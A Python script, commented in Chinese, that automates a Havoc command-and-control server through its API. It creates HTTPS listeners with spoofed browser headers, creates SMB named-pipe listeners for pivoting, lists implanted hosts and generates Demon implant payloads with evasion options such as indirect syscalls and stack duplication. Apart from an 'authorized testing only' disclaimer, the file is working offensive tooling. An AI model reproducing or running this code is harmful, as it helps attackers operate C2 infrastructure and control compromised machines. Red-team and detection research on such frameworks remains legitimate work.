#!/usr/bin/env python3
"""Havoc C2 基础设施构建 Agent - 管理 Havoc C2 框架的部署和监听器配置。

# 仅用于授权渗透测试和实验室环境。
"""

import json
import logging
import argparse
import subprocess
from datetime import datetime

import requests

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger(__name__)

HAVOC_DEFAULT_PORT = 40056


def havoc_api_request(teamserver, endpoint, token, method="GET", data=None):
    """向 Havoc 团队服务器 API 发送经过认证的请求。"""
    url = f"https://{teamserver}/api/{endpoint}"
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    try:
        if method == "GET":
            resp = requests.get(url, headers=headers, timeout=15, verify=False)
        else:
            resp = requests.post(url, headers=headers, json=data or {}, timeout=15, verify=False)
        resp.raise_for_status()
        return resp.json()
    except requests.RequestException as e:
        logger.error("Havoc API 请求失败: %s", e)
        return {"error": str(e)}


def list_listeners(teamserver, token):
    """列出团队服务器上的活跃监听器。"""
    data = havoc_api_request(teamserver, "listeners", token)
    listeners = data.get("listeners", [])
    logger.info("发现 %d 个活跃监听器", len(listeners))
    return listeners


def create_https_listener(teamserver, token, name, bind_addr, bind_port, hosts, secure=True):
    """创建 HTTPS 监听器。"""
    config = {
        "name": name,
        "protocol": "Https",
        "host": bind_addr,
        "port": bind_port,
        "hosts": hosts,
        "secure": secure,
        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "headers": ["Content-Type: application/json", "X-Forwarded-For: 127.0.0.1"],
    }
    result = havoc_api_request(teamserver, "listeners", token, method="POST", data=config)
    logger.info("已在 %s:%d 上创建 HTTPS 监听器 '%s'", bind_addr, bind_port, name)
    return result


def create_smb_listener(teamserver, token, name, pipe_name):
    """创建用于枢纽的 SMB 命名管道监听器。"""
    config = {"name": name, "protocol": "Smb", "pipe_name": pipe_name}
    result = havoc_api_request(teamserver, "listeners", token, method="POST", data=config)
    logger.info("已在管道 %s 上创建 SMB 监听器 '%s'", pipe_name, name)
    return result


def list_agents(teamserver, token):
    """列出已连接的代理（demons）。"""
    data = havoc_api_request(teamserver, "agents", token)
    agents = data.get("agents", [])
    logger.info("发现 %d 个已连接代理", len(agents))
    return [{"id": a.get("agent_id"), "hostname": a.get("hostname"), "username": a.get("username"),
             "os": a.get("os"), "process": a.get("process_name"), "pid": a.get("pid"),
             "last_callback": a.get("last_callback"), "sleep": a.get("sleep")} for a in agents]


def generate_payload(teamserver, token, listener_name, payload_type="exe", arch="x64"):
    """生成 Havoc Demon 载荷。"""
    config = {
        "listener": listener_name,
        "arch": arch,
        "format": payload_type,
        "config": {
            "sleep": 5,
            "jitter": 20,
            "indirect_syscalls": True,
            "stack_duplication": True,
            "sleep_technique": "WaitForSingleObjectEx",
        },
    }
    result = havoc_api_request(teamserver, "payloads/generate", token, method="POST", data=config)
    logger.info("已为监听器 '%s' 生成 %s 载荷", listener_name, payload_type)
    return result


def assess_infrastructure(listeners, agents):
    """评估 C2 基础设施的健康状态和覆盖范围。"""
    assessment = {
        "listener_count": len(listeners),
        "agent_count": len(agents),
        "protocols_in_use": list(set(l.get("protocol", "unknown") for l in listeners)),
        "unique_hosts": list(set(a.get("hostname", "unknown") for a in agents)),
        "stale_agents": [],
        "recommendations": [],
    }
    for agent in agents:
        sleep_val = agent.get("sleep", 0)
        if sleep_val > 60:
            assessment["stale_agents"].append(agent.get("id"))
    if not any(l.get("protocol") == "Smb" for l in listeners):
        assessment["recommendations"].append("添加 SMB 监听器以支持内部枢纽")
    if len(listeners) < 2:
        assessment["recommendations"].append("添加冗余监听器以提高韧性")
    if not agents:
        assessment["recommendations"].append("无活跃代理 - 请部署载荷")
    return assessment


def generate_report(listeners, agents, assessment):
    """生成 C2 基础设施报告。"""
    report = {
        "timestamp": datetime.utcnow().isoformat(),
        "disclaimer": "仅用于授权渗透测试和实验室环境",
        "listeners": listeners,
        "agents": agents,
        "infrastructure_assessment": assessment,
    }
    print(f"C2 报告: {len(listeners)} 个监听器, {len(agents)} 个代理, "
          f"{len(assessment.get('recommendations', []))} 条建议")
    return report


def main():
    parser = argparse.ArgumentParser(description="Havoc C2 基础设施构建器（仅限授权测试）")
    parser.add_argument("--teamserver", required=True, help="团队服务器地址（host:port）")
    parser.add_argument("--token", required=True, help="API 认证令牌")
    parser.add_argument("--action", choices=["status", "create-listener", "generate-payload", "full-report"],
                        default="full-report")
    parser.add_argument("--listener-name", default="https-primary")
    parser.add_argument("--bind-port", type=int, default=443)
    parser.add_argument("--output", default="havoc_c2_report.json")
    args = parser.parse_args()

    listeners = list_listeners(args.teamserver, args.token)
    agents = list_agents(args.teamserver, args.token)
    assessment = assess_infrastructure(listeners, agents)
    report = generate_report(listeners, agents, assessment)
    with open(args.output, "w") as f:
        json.dump(report, f, indent=2)
    logger.info("报告已保存至 %s", args.output)


if __name__ == "__main__":
    main()
